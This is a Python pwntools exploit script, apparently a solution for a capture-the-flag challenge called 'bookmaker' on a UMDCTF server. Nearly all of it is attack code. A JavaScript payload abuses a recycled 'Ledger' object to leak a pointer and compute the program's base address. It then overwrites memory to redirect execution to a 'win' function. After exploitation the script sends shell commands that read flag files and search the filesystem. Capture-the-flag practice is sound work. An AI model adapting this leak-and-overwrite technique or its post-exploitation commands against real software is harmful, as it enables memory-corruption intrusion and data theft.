#!/usr/bin/env python3
from pwn import *

context.log_level = 'info'

REMOTE = True

js = '''
var l = new Ledger(0x30);
l.recycle();
var id = mintWire();
var v = new Uint8Array(l.view());
var fn = 0n;
for (var i = 0; i < 8; i++) fn |= BigInt(v[0x18+i]) << BigInt(i*8);
var pie = fn - 0xb390n;
print("PIE base:", pie.toString(16));
var win = pie + 0xb3c0n;
var data_4cc108 = pie + 0xcc108n;
for (var i = 0; i < 8; i++) v[i] = Number((data_4cc108 >> BigInt(i*8)) & 0xffn);
for (var i = 0; i < 8; i++) v[8+i] = 0;
v[8] = 8;
var buf = new ArrayBuffer(8);
var bv = new Uint8Array(buf);
for (var i = 0; i < 8; i++) bv[i] = Number((win >> BigInt(i*8)) & 0xffn);
wireWrite(id, buf);
settle("pwned");
__END_MARKET_SCRIPT__
'''

if REMOTE:
    p = remote('challs.umdctf.io', 30307)
else:
    p = process('./bookmaker')

p.send(js.encode())
p.sendline(b'cat flag* /flag* /home/*/flag* 2>/dev/null; ls /')
p.sendline(b'echo === ; find / -name "flag*" 2>/dev/null')
import time; time.sleep(2)
data = p.recv(timeout=3)
print(data.decode(errors='replace'))
p.interactive()
